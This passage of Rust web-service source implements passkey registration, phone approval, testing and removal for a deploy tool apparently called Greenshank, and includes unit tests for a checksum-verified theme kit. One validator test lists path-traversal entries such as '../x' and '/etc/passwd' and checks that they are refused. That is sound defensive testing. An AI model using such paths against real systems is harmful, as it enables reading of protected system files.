            "<label class=\"form-label\" for=\"keyCode\">One-time code from <span class=\"mono\">gshank passkey-code</span></label><input id=\"keyCode\" autocomplete=\"one-time-code\" autocapitalize=\"off\" autocorrect=\"off\" spellcheck=\"false\" maxlength=\"8\" required><button class=\"house-btn\" id=\"checkCodeBtn\">Check code</button>",
            " hidden",
        )
    } else {
        ("", "")
    };
    let _ = write!(
        body,
        "<section class=\"panel\" id=\"register\" aria-labelledby=\"reg-h\" data-challenge=\"{challenge}\" data-text=\"{}\" data-rpid=\"{}\" data-user=\"{}\" data-user-id=\"{}\" data-creds=\"{}\" data-url=\"/passkeys\" data-code-url=\"/passkeys/code\" data-pending-url=\"/passkeys/pending\">\
         <div class=\"panel-head\"><h2 id=\"reg-h\">Register a passkey</h2></div><div class=\"panel-body\"><p class=\"muted\">{}</p>\
         <div class=\"form-row col stretch maxw-420\"><label class=\"form-label\" for=\"keyName\">Name, for example iPhone</label><input id=\"keyName\" maxlength=\"60\">{code_field}<button class=\"house-btn\" id=\"createBtn\"{create_hidden}>Create passkey</button><button class=\"house-btn\" id=\"phoneBtn\" hidden>Approve it from my phone</button><button class=\"house-btn\" id=\"confirmBtn\" hidden>Confirm with a passkey on this device</button></div><p class=\"muted fs-13 mt-10\">Adding a security key such as a YubiKey works best from a desktop browser, where you can also set its PIN.</p><div class=\"mt-12\" id=\"registerOut\" aria-live=\"polite\" tabindex=\"-1\"></div></div></section></div></main>",
        esc(&text),
        esc(&w.rp_id),
        esc(&w.cfg.approver),
        URL_SAFE_NO_PAD.encode(uid),
        esc(&all_creds),
        if first {
            "The first passkey also needs a one-time code: run gshank passkey-code in a terminal, type it below and check it. Then create the passkey; your phone or key asks for your fingerprint, face or PIN."
        } else {
            "Create the new passkey on this device, then approve it from your phone: open Greenshank there and it shows the new passkey waiting."
        }
    );
    page(mesh_nav(&w).await, "Passkeys", "passkeys", wait as usize, &who(&h), &body).into_response()
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct NewKey {
    name: String,
    credential_id: String,
    client_data_json: String,
    /// The authenticator's attestation object (CBOR), base64url.
    attestation_object: String,
    /// The browser's `getPublicKey()`: SPKI DER, base64url.
    public_key: String,
    /// The CLI's one-time code (required for the first passkey).
    #[serde(default)]
    code: Option<String>,
    /// A touch from a current passkey (required once any exists).
    approval: Option<Touch>,
}

/// Check a one-time code (case doesn't matter: phones capitalise). `use_it` spends it on
/// success; every wrong guess counts, and 5 kill the code.
fn try_code(w: &Web, given: &str, use_it: bool) -> Result<(), String> {
    let mut slot = w.app.first_key_code.lock().unwrap_or_else(|e| e.into_inner());
    let mut misses = w.code_misses.lock().unwrap_or_else(|e| e.into_inner());
    let given = given.trim().to_lowercase();
    let ok = match &*slot {
        Some((c, at)) if at.elapsed() < FIRST_KEY_CODE_TTL => constant_time_eq(c.as_bytes(), given.as_bytes()),
        Some(_) => {
            *slot = None;
            return Err("that code has expired; run gshank passkey-code again".into());
        }
        None => return Err("there is no code waiting; run gshank passkey-code in a terminal".into()),
    };
    if ok {
        if use_it {
            *slot = None;
            *misses = 0;
        }
        return Ok(());
    }
    *misses += 1;
    if *misses >= 5 {
        *slot = None;
        *misses = 0;
        return Err("that code is wrong, and that was the fifth try; run gshank passkey-code for a new one".into());
    }
    Err(format!("that code is wrong ({} tries left)", 5 - *misses))
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct CodeCheck {
    code: String,
}

/// The first step of registering the first passkey: is the code right? (Not used up yet.)
async fn check_code(State(w): State<Web>, Json(c): Json<CodeCheck>) -> Response {
    match try_code(&w, &c.code, false) {
        Ok(()) => noted(Json(json!({ "ok": true })).into_response(), "one-time code checked"),
        Err(e) => jerr(StatusCode::BAD_REQUEST, e),
    }
}

fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    a.len() == b.len() && a.iter().zip(b).fold(0u8, |acc, (x, y)| acc | (x ^ y)) == 0
}

fn b64(s: &str, what: &str) -> Result<Vec<u8>, String> {
    URL_SAFE_NO_PAD.decode(s).map_err(|_| format!("the {what} isn't base64url"))
}

/// A create ceremony from this page, checked: a creation for this site over a challenge we
/// gave out in the last 10 minutes, and the authenticator's own data (this site, you present
/// and verified, this credential, ES256). Returns the challenge, its text and the pinned key.
fn check_created(w: &Web, k: &NewKey) -> Result<(String, String, String), String> {
    let cd: serde_json::Value = serde_json::from_slice(&b64(&k.client_data_json, "client data")?).map_err(|_| "bad client data".to_string())?;
    let (att, cred_bytes, spki) = (b64(&k.attestation_object, "attestation")?, b64(&k.credential_id, "credential id")?, b64(&k.public_key, "public key")?);
    let challenge = cd["challenge"].as_str().unwrap_or("").to_string();
    // Used up only when the registration succeeds, so a failed attempt can be retried.
    let text = {
        let r = w.registrations.lock().unwrap_or_else(|e| e.into_inner());
        match r.get(&challenge) {
            Some((t, at)) if at.elapsed() < REGISTRATION_TTL => t.clone(),
            _ => return Err("this page waited too long (over 10 minutes); reload it and start again".into()),
        }
    };
    if cd["type"] != "webauthn.create" || cd["origin"] != w.cfg.origin.as_str() || cd["crossOrigin"] == true || !cd["topOrigin"].is_null() {
        return Err("the passkey was not made on this page".into());
    }
    webauthn_reg::check(&att, &w.rp_id, &cred_bytes, &spki).map_err(|e| format!("{e:#}"))?;
    let pinned = format!("es256:{}", k.public_key);
    if passkey::parse_pinned_key(&pinned).is_err() {
        return Err("that passkey isn't an ES256 (P-256) key".into());
    }
    Ok((challenge, text, pinned))
}

async fn register(State(w): State<Web>, h: HeaderMap, Json(k): Json<NewKey>) -> Response {
    let by = format!("web:{}", who(&h));
    let fail = |m: String| jerr(StatusCode::BAD_REQUEST, m);
    let (challenge, text, pinned) = match check_created(&w, &k) {
        Ok(x) => x,
        Err(m) => return fail(m),
    };
    let name: String = k.name.chars().filter(|c| !c.is_control()).take(60).collect();
    let name = if name.trim().is_empty() { "passkey".to_string() } else { name };
    // The one-time code: one use, and gone after 5 wrong guesses.
    let code_ok = match k.code.as_deref() {
        None => Ok(()),
        Some(given) => try_code(&w, given, true),
    };
    let (origin, cred, pinned2) = (w.cfg.origin.clone(), k.credential_id.clone(), pinned.clone());
    let saved = w
        .app
        .blocking(move |c| {
            let existing = db::passkeys(c)?;
            if existing.is_empty() {
                match &code_ok {
                    Ok(()) if k.code.is_some() => {}
                    Ok(()) => anyhow::bail!("the first passkey needs the one-time code from gshank passkey-code"),
                    Err(e) => anyhow::bail!("{e}"),
                }
            } else {
                // The current key's touch signs this registration *and the new key*, so it can't
                // be reused to add some other key.
                let a = k.approval.as_ref().ok_or_else(|| anyhow::anyhow!("touch a passkey you already have first"))?;
                let bound = format!("{text}key={}\n", k.public_key);
                passkey::verify(&bound, &a.assertion(), &origin, &keys_for(c, &a.credential_id)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))?;
            }
            db::add_passkey(c, &cred, &pinned2, &name, &by, now_ms())
        })
        .await;
    if saved.is_ok() {
        w.registrations.lock().unwrap_or_else(|e| e.into_inner()).remove(&challenge);
    }
    match saved {
        Ok(()) => noted(
            Json(json!({
                "message": format!("Registered (fingerprint {}). Now pin it on each gated machine: add this key to passkeys in /services/greenshank-receive/envs.toml with sudoedit, and check the machine shows the same fingerprint.", webauthn_reg::fingerprint(&pinned)),
                "pinned_key": pinned,
            }))
            .into_response(),
            format!("passkey {} registered, fingerprint {}", k.credential_id, webauthn_reg::fingerprint(&pinned)),
        ),
        Err(e) => fail(format!("{e:#}")),
    }
}

/// A passkey's name as an add-key text allows it: letters, digits, space, `.`, `_`, `-`.
fn key_name(raw: &str) -> String {
    let n: String = raw.chars().filter(|c| c.is_ascii_alphanumeric() || " ._-".contains(*c)).take(60).collect();
    let n = n.trim().to_string();
    if n.is_empty() { "passkey".into() } else { n }
}

/// The desktop's half (docs/passkey-add.md): a passkey made on this page, checked, waits for
/// a touch of one the approver already has, from their phone. Nothing is added yet.
async fn pending_key(State(w): State<Web>, h: HeaderMap, Json(k): Json<NewKey>) -> Response {
    let (challenge, _, pinned) = match check_created(&w, &k) {
        Ok(x) => x,
        Err(m) => return jerr(StatusCode::BAD_REQUEST, m),
    };
    if w.app.blocking(db::passkeys).await.map(|v| v.is_empty()).unwrap_or(true) {
        return jerr(StatusCode::BAD_REQUEST, "the first passkey is added with the one-time code instead");
    }
    let (mut nonce, mut id) = ([0u8; 16], [0u8; 12]);
    let rnd = std::fs::File::open("/dev/urandom").and_then(|mut f| std::io::Read::read_exact(&mut f, &mut nonce).and_then(|()| std::io::Read::read_exact(&mut f, &mut id)));
    if rnd.is_err() {
        return jerr(StatusCode::INTERNAL_SERVER_ERROR, "no randomness");
    }
    let now = now_ms() / 1000;
    let add = gshank_statement::AddKey {
        origin: w.cfg.origin.clone(),
        key: pinned.clone(),
        name: key_name(&k.name),
        made: now,
        not_before: now,
        not_after: now + 3600,
        nonce: hex(&nonce),
    };
    let statement = add.to_text();
    if gshank_statement::AddKey::parse(&statement).is_err() {
        return jerr(StatusCode::BAD_REQUEST, "this passkey can't be written as an add-key (its origin or key)");
    }
    let id = hex(&id);
    {
        let mut p = w.pending_keys.lock().unwrap_or_else(|e| e.into_inner());
        p.retain(|_, v| v.made.elapsed() < PENDING_KEY_TTL);
        if p.len() >= 8 {
            return jerr(StatusCode::TOO_MANY_REQUESTS, "8 passkeys are already waiting; approve or let them lapse first");
        }
        p.insert(
            id.clone(),
            PendingKey {
                credential_id: k.credential_id.clone(),
                pinned: pinned.clone(),
                name: add.name.clone(),
                statement,
                made: Instant::now(),
                made_ms: now_ms(),
                by: format!("web:{}", who(&h)),
                approval: None,
                results: vec![],
            },
        );
    }
    w.registrations.lock().unwrap_or_else(|e| e.into_inner()).remove(&challenge);
    let fp = webauthn_reg::fingerprint(&pinned);
    noted(
        Json(json!({ "id": id, "fingerprint": fp, "state_url": format!("/passkeys/p/{id}/state"), "message": format!("Made. Now open Greenshank on your phone: it shows \"{}\" (fingerprint {fp}) waiting. Approve it there.", add.name) })).into_response(),
        format!("passkey {} (fingerprint {fp}) made, waiting for approval as {id}", k.credential_id),
    )
}

/// The gated machines a new key goes to: each host with a gated env.
async fn gated_hosts(w: &Web) -> Vec<String> {
    let mut h: Vec<String> = w.app.blocking(db::envs).await.unwrap_or_default().into_iter().filter(|e| e.gated).map(|e| e.host).collect();
    h.sort();
    h.dedup();
    h
}

/// The phone's page for one waiting passkey: what it is, where it goes, and the button.
async fn pending_key_page(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<String>) -> Response {
    let p = w.pending_keys.lock().unwrap_or_else(|e| e.into_inner()).get(&id).cloned().filter(|p| p.made.elapsed() < PENDING_KEY_TTL);
    let Some(p) = p else { return plain(StatusCode::NOT_FOUND, "No such passkey waiting: it was approved, or it lapsed after an hour.") };
    let keys = w.app.blocking(db::passkeys).await.unwrap_or_default();
    let hosts = gated_hosts(&w).await;
    let mut body = format!(
        "<main>{}<div class=\"ap-head\"><h1>Add passkey {}</h1>{}</div><div class=\"stack\">\
         <div class=\"warn-box\">Approve only if you just made this passkey yourself. Once approved, it can approve deploys on {} after 24 hours. Your monitoring pages you when it is added, and you can cancel it on each machine until then.</div>\
         <section class=\"panel\"><div class=\"panel-body\"><ul class=\"facts\" role=\"list\"><li><span>Fingerprint {}</span></li><li><span>Made {} by {}</span></li></ul></div></section>",
        crumbs("/passkeys", "Passkeys", "Add passkey"),
        esc(&p.name),
        if p.approval.is_some() { status("good", "good", "Approved") } else { status("quiet", "wait", "Waiting for you") },
        esc(&hosts.iter().map(|h| capital(h)).collect::<Vec<_>>().join(", ")),
        mono(&webauthn_reg::fingerprint(&p.pinned)),
        time(p.made_ms as i64),
        esc(&asker(&p.by, &w.cfg.approver).to_lowercase()),
    );
    // Before approval, and again while a machine missed it (approving again re-sends it).
    if p.approval.is_none() || p.results.iter().any(|r| !r.1) {
        let _ = write!(
            body,
            "<section class=\"panel panel-body\" id=\"keyApprove\" data-challenge=\"{}\" data-rpid=\"{}\" data-creds=\"{}\" data-url=\"/passkeys/p/{id}/approve\"><button class=\"house-btn house-btn-primary\" id=\"keyApproveBtn\">Approve with a passkey you already have</button><div class=\"mt-12\" id=\"keyApproveOut\" aria-live=\"polite\" tabindex=\"-1\"></div></section>",
            passkey::challenge_for(&p.statement),
            esc(&w.rp_id),
            esc(&keys.iter().filter(|k| k.public_key != p.pinned).map(|k| k.credential_id.clone()).collect::<Vec<_>>().join(",")),
        );
    }
    if !p.results.is_empty() {
        body.push_str(&panel("res-h", "What each machine said", "", &results_list(&p.results)));
    }
    body.push_str("</div></main>");
    page(mesh_nav(&w).await, "Add passkey", "passkeys", 0, &who(&h), &body).into_response()
}

fn results_list(results: &[(String, bool, String)]) -> String {
    if results.is_empty() {
        return String::new();
    }
    let mut o = String::from("<ul class=\"rows\" role=\"list\">");
    for (host, ok, msg) in results {
        let _ = write!(
            o,
            "<li class=\"gs-row\"><span>{}</span><span class=\"what\">{}<small>{}</small></span><span></span></li>",
            if *ok { status("good", "good", "Added") } else { status("bad", "bad", "Not added") },
            esc(&capital(host)),
            esc(msg)
        );
    }
    o.push_str("</ul>");
    o
}

/// For the desktop page, which waits for the phone.
async fn pending_key_state(State(w): State<Web>, UrlPath(id): UrlPath<String>) -> Response {
    let p = w.pending_keys.lock().unwrap_or_else(|e| e.into_inner()).get(&id).cloned();
    match p {
        Some(p) if p.made.elapsed() < PENDING_KEY_TTL => {
            let words = if p.approval.is_none() {
                "Waiting for your phone.".to_string()
            } else {
                let ok = p.results.iter().filter(|r| r.1).count();
                format!("Approved. Added on {ok} of {} machine(s); each counts it after 24 hours.", p.results.len())
            };
            noted(Json(json!({ "approved": p.approval.is_some(), "words": words, "results": p.results })).into_response(), "")
        }
        _ => jerr(StatusCode::NOT_FOUND, "no such passkey waiting (approved long ago, or lapsed)"),
    }
}

/// The phone's touch: check it against the server's keys, add the key to the server's list,
/// then send the add-key to every gated machine, whose root helper checks it again against
/// its own keys pinned by hand. Approving again re-sends the same touch while it is fresh,
/// for a machine that missed it.
async fn approve_key(State(w): State<Web>, UrlPath(id): UrlPath<String>, Json(t): Json<Touch>) -> Response {
    let p = w.pending_keys.lock().unwrap_or_else(|e| e.into_inner()).get(&id).cloned().filter(|p| p.made.elapsed() < PENDING_KEY_TTL);
    let Some(p) = p else { return jerr(StatusCode::NOT_FOUND, "no such passkey waiting: it lapsed after an hour; make it again") };
    let (origin, stmt, cred) = (w.cfg.origin.clone(), p.statement.clone(), t.credential_id.clone());
    let assertion = t.assertion();
    let checked = w.app.blocking(move |c| passkey::verify(&stmt, &assertion, &origin, &keys_for(c, &cred)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))).await;
    if let Err(e) = checked {
        return noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), format!("add-key {id} refused: {e:#}"));
    }
    if p.pinned == keys_for_pinned(&w, &t.credential_id).await {
        return jerr(StatusCode::BAD_REQUEST, "a passkey can't approve itself");
    }
    let (cred, pinned, name, by) = (p.credential_id.clone(), p.pinned.clone(), p.name.clone(), p.by.clone());
    let saved = w
        .app
        .blocking(move |c| {
            if db::passkeys(c)?.iter().any(|k| k.credential_id == cred) {
                return Ok(());
            }
            db::add_passkey(c, &cred, &pinned, &name, &by, now_ms())
        })
        .await;
    if let Err(e) = saved {
        return jerr(StatusCode::INTERNAL_SERVER_ERROR, format!("{e:#}"));
    }
    let approval = json!({ "authenticator_data": t.authenticator_data, "client_data_json": t.client_data_json, "signature": t.signature });
    let mut results = vec![];
    for host in gated_hosts(&w).await {
        let _permit = w.ssh.clone().acquire_owned().await;
        let (tr, h2, st, ap) = (w.app.transport.clone(), host.clone(), p.statement.clone(), approval.clone());
        let sent = tokio::task::spawn_blocking(move || deploy::send_signed(tr.as_ref(), &h2, "add-key", &st, &ap)).await.map_err(anyhow::Error::from).and_then(|r| r);
        results.push(match sent {
            Ok((o, m)) if o == "key_added" => (host, true, m),
            Ok((o, m)) => (host, false, format!("{o}: {m}")),
            Err(e) => (host, false, format!("not reached: {e:#}")),
        });
    }
    let fp = webauthn_reg::fingerprint(&p.pinned);
    let summary = results.iter().map(|(h, ok, m)| format!("{h}: {} ({m})", if *ok { "added" } else { "not added" })).collect::<Vec<_>>().join("; ");
    if let Some(e) = w.pending_keys.lock().unwrap_or_else(|e| e.into_inner()).get_mut(&id) {
        e.approval = Some(approval);
        e.results = results.clone();
    }
    let missed = results.iter().filter(|r| !r.1).count();
    noted(
        Json(json!({ "message": if results.is_empty() { format!("Approved. Passkey {fp} is on Greenshank's list; no machine is gated yet.") } else if missed == 0 { format!("Approved. Passkey {fp} is added on every gated machine; it can approve from 24 hours from now.") } else { format!("Approved, but {missed} machine(s) didn't add it (below). Approve again within the hour to send it again.") }, "results": results })).into_response(),
        format!("add-key {id}: passkey {} (fingerprint {fp}) approved with passkey {}: {summary}", p.credential_id, t.credential_id),
    )
}

/// The text a touch signs to remove one key: names the key and this page load's nonce, so a
/// touch can't remove another key or be replayed after the page's five minutes.
fn remove_key_text(origin: &str, pinned: &str, nonce: &str) -> String {
    format!("greenshank-removekey/1\norigin={origin}\nkey={pinned}\nnonce={nonce}\n")
}

/// A statement no machine or mesh check accepts, signed only to test a passkey.
fn test_key_text(origin: &str, nonce: &str) -> String {
    format!("greenshank-testkey/1\norigin={origin}\nnonce={nonce}\nThis approves nothing.\n")
}

/// Check a test signature and say plainly what Greenshank saw: which key it was, or
/// why it was refused. Nothing is stored; the page's nonce stays usable.
async fn test_key(State(w): State<Web>, Query(q): Query<RemoveQuery>, Json(t): Json<Touch>) -> Response {
    let fresh = w.removals.lock().unwrap_or_else(|e| e.into_inner()).get(&q.nonce).is_some_and(|at| at.elapsed() < REGISTRATION_TTL);
    if !fresh {
        return jerr(StatusCode::BAD_REQUEST, "this page is more than 10 minutes old; reload it and try again");
    }
    let (origin, cred, text) = (w.cfg.origin.clone(), t.credential_id.clone(), test_key_text(&w.cfg.origin, &q.nonce));
    let mesh_keys = w.app.mesh.as_ref().map(|m| m.keys.active());
    let assertion = t.assertion();
    let found = w.app.blocking(move |c| Ok(db::passkeys(c)?.into_iter().find(|k| k.credential_id == cred))).await;
    let k = match found {
        Ok(Some(k)) => k,
        Ok(None) => {
            let short: String = t.credential_id.chars().take(12).collect();
            return noted(
                jerr(
                    StatusCode::BAD_REQUEST,
                    format!(
                        "this device signed with a passkey Greenshank doesn't have on its list (its ID starts {short}). It may be a key made somewhere else, such as the browser's own password manager"
                    ),
                ),
                format!("passkey test: unknown credential starting {short}"),
            );
        }
        Err(e) => return jerr(StatusCode::INTERNAL_SERVER_ERROR, format!("{e:#}")),
    };
    let fp = webauthn_reg::fingerprint(&k.public_key);
    if let Err(e) = passkey::verify(&text, &assertion, &origin, std::slice::from_ref(&k.public_key)) {
        return noted(jerr(StatusCode::BAD_REQUEST, format!("{} (fingerprint {fp}) was refused: {}", k.name, e.0)), format!("passkey test: {} ({fp}) refused: {}", k.name, e.0));
    }
    let mesh = match &mesh_keys {
        Some(among) if crate::mesh::MeshKeys::contains(among, &k.public_key) => " The mesh trusts it for its tables.",
        Some(_) => " The mesh doesn't trust it, so it can't approve a mesh table.",
        None => "",
    };
    noted(
        Json(json!({ "message": format!("{} (fingerprint {fp}) works: Greenshank checked its signature.{mesh} Each gated machine also checks it against its own list.", k.name) }))
            .into_response(),
        format!("passkey test: {} ({fp}) ok", k.name),
    )
}

#[derive(Deserialize)]
struct RemoveQuery {
    nonce: String,
}

/// Remove a passkey from Greenshank's list, with a touch of any key it knows (the one going
/// too). Never the last key, nor the last one the mesh trusts. Gated machines keep their own
/// copies; the answer says how to drop it there.
async fn remove_key(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>, Query(q): Query<RemoveQuery>, Json(t): Json<Touch>) -> Response {
    let fresh = w.removals.lock().unwrap_or_else(|e| e.into_inner()).get(&q.nonce).is_some_and(|at| at.elapsed() < REGISTRATION_TTL);
    if !fresh {
        return jerr(StatusCode::BAD_REQUEST, "this page is more than 10 minutes old; reload it and try again");
    }
    let (origin, cred, nonce) = (w.cfg.origin.clone(), t.credential_id.clone(), q.nonce.clone());
    let mesh_keys = w.app.mesh.as_ref().map(|m| m.keys.active());
    let assertion = t.assertion();
    let done = w
        .app
        .blocking(move |c| {
            let keys = db::passkeys(c)?;
            let k = keys.iter().find(|k| k.id == id).ok_or_else(|| anyhow::anyhow!("that passkey is already gone"))?.clone();
            passkey::verify(&remove_key_text(&origin, &k.public_key, &nonce), &assertion, &origin, &keys_for(c, &cred)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))?;
            if keys.len() < 2 {
                anyhow::bail!("this is the only passkey; add another before removing it");
            }
            if let Some(among) = &mesh_keys
                && crate::mesh::MeshKeys::contains(among, &k.public_key)
                && keys.iter().filter(|o| crate::mesh::MeshKeys::contains(among, &o.public_key)).count() < 2
            {
                anyhow::bail!("this is the only passkey the mesh trusts; it couldn't approve a mesh table without it");
            }
            if !db::remove_passkey(c, id, &k.public_key)? {
                anyhow::bail!("that passkey is already gone");
            }
            // The machines that take gated deploys each keep their own copy ("not where to run it").
            let mut hosts: Vec<String> = db::envs(c)?.into_iter().filter(|e| e.gated).map(|e| e.host).collect();
            hosts.sort();
            hosts.dedup();
            Ok((k, hosts))
        })
        .await;
    match done {
        Ok((k, hosts)) => {
            let machines = match hosts.as_slice() {
                [] => "No machine here takes gated deploys, so there is nothing more to do.".to_string(),
                [h] => format!("{h} keeps its own copy until you drop it there. On {h}, as yourself, run:"),
                _ => format!("Each machine that takes gated deploys keeps its own copy until you drop it there: {}. On each of them, as yourself, run:", hosts.join(", ")),
            };
            w.removals.lock().unwrap_or_else(|e| e.into_inner()).remove(&q.nonce);
            let fp = webauthn_reg::fingerprint(&k.public_key);
            noted(
                Json(json!({
                    "message": format!("Removed {} from Greenshank.", k.name),
                    // The page asks the device to drop exactly this key, and only when it matches.
                    "removed": k.credential_id,
                    "machines": machines,
                    "cancel": (!hosts.is_empty()).then(|| format!("sudo /services/greenshank-receive/bin/gshank-recv-helper passkey-cancel {fp}")),
                    "by_hand": "For a key pinned by hand, take it out of passkeys in /services/greenshank-receive/envs.toml with sudoedit instead.",
                }))
                .into_response(),
                format!("passkey {} (fingerprint {fp}, {}) removed by web:{} with passkey {}", k.credential_id, k.name, who(&h), t.credential_id),
            )
        }
        Err(e) => noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), format!("passkey row {id} remove refused: {e:#}")),
    }
}

/// The pinned key of a credential the server knows ("" if none).
async fn keys_for_pinned(w: &Web, credential_id: &str) -> String {
    let c = credential_id.to_string();
    w.app.blocking(move |db| keys_for(db, &c)).await.ok().and_then(|v| v.into_iter().next()).unwrap_or_default()
}

#[cfg(test)]
mod tests {
    #[test]
    fn both_drop_downs_are_house_drops() {
        for html in [super::filter_form("/builds", None, &["a".into()]), super::lock_period("prod-hello")] {
            let (open, close) = (html.matches("<select").count(), html.matches("</select></span>").count());
            assert!(open == 1 && close == 1 && html.contains("<span class=\"house-drop\"><select") && html.contains("house-select"), "{html}");
        }
    }

    use super::*;

    /// A small kit in a temp folder, laid out as a deploy fills `theme_dir`.
    fn kit_dir() -> tempfile::TempDir {
        let d = tempfile::tempdir().unwrap();
        let w = |rel: &str, body: &[u8]| {
            let p = d.path().join(rel);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, body).unwrap();
        };
        w("kit.css", b"@font-face { src: url(\"fonts/a-latin.woff2\") format(\"woff2\"); }\n.dot { background: url(birds/mon.svg); }\n");
        w("kit-theme.js", b"/* pre-paint */");
        w("kit.js", b"/* shell */");
        w("fonts/a-latin.woff2", b"wOF2....");
        w("fonts/OFL-a.txt", b"licence");
        w("birds/greenshank.svg", b"<svg>g</svg>");
        w("birds/mon.svg", b"<svg>c</svg>");
        d
    }

    #[test]
    fn a_theme_kit_is_read_once_with_its_links_fingerprinted() {
        let d = kit_dir();
        let k = Kit::load(d.path()).unwrap();
        assert!(k.css.contains(&format!("url(\"fonts/a-latin.woff2?v={}\")", k.v)) && k.css.contains(&format!("url(birds/mon.svg?v={})", k.v)), "{}", k.css);
        assert_eq!(k.fonts.iter().map(|(n, _)| n.as_str()).collect::<Vec<_>>(), ["a-latin.woff2"], "the licence beside the fonts is not served");
        assert_eq!(k.bird(), b"<svg>g</svg>");
        // A changed file changes the fingerprint.
        std::fs::write(d.path().join("kit.js"), "/* shell 2 */").unwrap();
        assert_ne!(Kit::load(d.path()).unwrap().v, k.v);
    }

    #[test]
    fn a_theme_kit_with_a_file_missing_or_linked_refuses_the_start_and_names_it() {
        for (rel, how) in [("kit.css", "missing"), ("kit-theme.js", "missing"), ("kit.js", "missing"), ("birds/greenshank.svg", "missing"), ("fonts", "missing")] {
            let d = kit_dir();
            let p = d.path().join(rel);
            if p.is_dir() {
                std::fs::remove_dir_all(&p).unwrap()
            } else {
                std::fs::remove_file(&p).unwrap()
            }
            let e = format!("{:#}", Kit::load(d.path()).unwrap_err());
            assert!(e.contains(&p.display().to_string()) && e.contains(how), "{rel}: {e}");
        }
        let d = kit_dir();
        let p = d.path().join("kit.js");
        std::fs::remove_file(&p).unwrap();
        std::os::unix::fs::symlink(d.path().join("kit-theme.js"), &p).unwrap();
        let e = format!("{:#}", Kit::load(d.path()).unwrap_err());
        assert!(e.contains("not a plain file"), "{e}");
    }

    /// A shared kit's release `releases/<tag>` under `top`, laid out as the kit's deploy fills
    /// it under the default `theme_names`, with `extra` added to its SHA256SUMS as given.
    fn house_release(top: &Path, tag: &str, shell: &str, extra: &str) {
        let k = top.join("releases").join(tag).join("kit");
        let mut sums = String::new();
        for (rel, body) in [
            ("kit.css", "@font-face { src: url(\"fonts/a-latin.woff2\"); }\n.dot { background: url(birds/mon.svg); }\n"),
            ("kit-theme.js", "/* pre-paint */"),
            ("kit.js", shell),
            ("fonts/a-latin.woff2", "wOF2...."),
            ("fonts/OFL-a.txt", "licence"),
            ("birds/greenshank.svg", "<svg>g</svg>"),
            ("birds/mon.svg", "<svg>c</svg>"),
        ] {
            std::fs::create_dir_all(k.join(rel).parent().unwrap()).unwrap();
            std::fs::write(k.join(rel), body).unwrap();
            sums += &format!("{}  {rel}\n", hex(&Sha256::digest(body.as_bytes())));
        }
        std::fs::write(k.join("SHA256SUMS"), sums + extra).unwrap();
    }

    fn point(top: &Path, tag: &str) {
        let tmp = top.join("current.new");
        let _ = std::fs::remove_file(&tmp);
        std::os::unix::fs::symlink(format!("releases/{tag}"), &tmp).unwrap();
        std::fs::rename(&tmp, top.join("current")).unwrap();
    }

    #[test]
    fn a_shared_kit_is_read_by_its_sums_under_its_own_names() {
        let d = tempfile::tempdir().unwrap();
        house_release(d.path(), "v3.3.2", "/* shell 3.3.2 */", "");
        let k = Kit::load_house(&d.path().join("releases/v3.3.2/kit"), &ThemeNames::default()).unwrap();
        assert_eq!(k.js, "/* shell 3.3.2 */");
        assert_eq!(k.theme_js, "/* pre-paint */");
        assert!(k.css.contains(&format!("url(\"fonts/a-latin.woff2?v={}\")", k.v)), "{}", k.css);
        assert_eq!(k.fonts.iter().map(|(n, _)| n.as_str()).collect::<Vec<_>>(), ["a-latin.woff2"], "the licence is checked, not served");
        assert_eq!(k.bird(), b"<svg>g</svg>");
    }

    #[test]
    fn a_shared_kit_that_fails_its_sums_or_limits_is_refused_and_says_why() {
        let sum0 = "0".repeat(64);
        for (name, extra, want) in [
            ("a changed file", "", "doesn't match its sum"),
            ("a listed file missing", &*format!("{sum0}  birds/gone.svg\n"), "birds/gone.svg is missing"),
            ("a path going up", &*format!("{sum0}  ../x\n"), "is not allowed"),
            ("a hidden part", &*format!("{sum0}  fonts/.x\n"), "is not allowed"),
            ("an absolute path", &*format!("{sum0}  /etc/passwd\n"), "is not allowed"),
            ("a binary marker", &*format!("{sum0} *x\n"), "is not `<sum>  <path>`"),
            ("an upper-case sum", &*format!("{}  x\n", "A".repeat(64)), "not a lowercase sha256"),
        ] {
            let d = tempfile::tempdir().unwrap();
            house_release(d.path(), "t", "/* shell */", extra);
            let kit = d.path().join("releases/t/kit");
            if name == "a changed file" {
                std::fs::write(kit.join("kit.js"), "/* changed */").unwrap();
            }
            let e = format!("{:#}", Kit::load_house(&kit, &ThemeNames::default()).unwrap_err());
            assert!(e.contains(want), "{name}: {e}");
        }
        // A listed file that is a link is refused, even with the right sum.
        let d = tempfile::tempdir().unwrap();
        house_release(d.path(), "t", "/* pre-paint */", "");
        let kit = d.path().join("releases/t/kit");
        std::fs::remove_file(kit.join("kit.js")).unwrap();
        std::os::unix::fs::symlink(kit.join("kit-theme.js"), kit.join("kit.js")).unwrap();
        assert!(format!("{:#}", Kit::load_house(&kit, &ThemeNames::default()).unwrap_err()).contains("not a plain file"));
        // More files than the limit.
        let d = tempfile::tempdir().unwrap();
        let empty = hex(&Sha256::digest(b""));
        let many: String = (0..=HOUSE_KIT_FILES).map(|i| format!("{empty}  f{i}\n")).collect();
        house_release(d.path(), "t", "/* shell */", &many);
        let kit = d.path().join("releases/t/kit");
        for i in 0..=HOUSE_KIT_FILES {
            std::fs::write(kit.join(format!("f{i}")), "").unwrap();
        }
        let e = format!("{:#}", Kit::load_house(&kit, &ThemeNames::default()).unwrap_err());
        assert!(e.contains("more than 200 files"), "{e}");
    }

    #[test]
    fn a_shared_kit_is_followed_and_a_bad_one_keeps_the_last_good() {
        let d = tempfile::tempdir().unwrap();
        let h = HouseKit { dir: d.path().to_path_buf(), names: ThemeNames::default(), seen: Mutex::default() };
        // No link yet: nothing from it (theme_dir's would be used).
        assert!(h.now().is_none());
        house_release(d.path(), "v3.3.0", "/* 3.3.0 */", "");
        house_release(d.path(), "v3.3.2", "/* 3.3.2 */", "");
        point(d.path(), "v3.3.0");
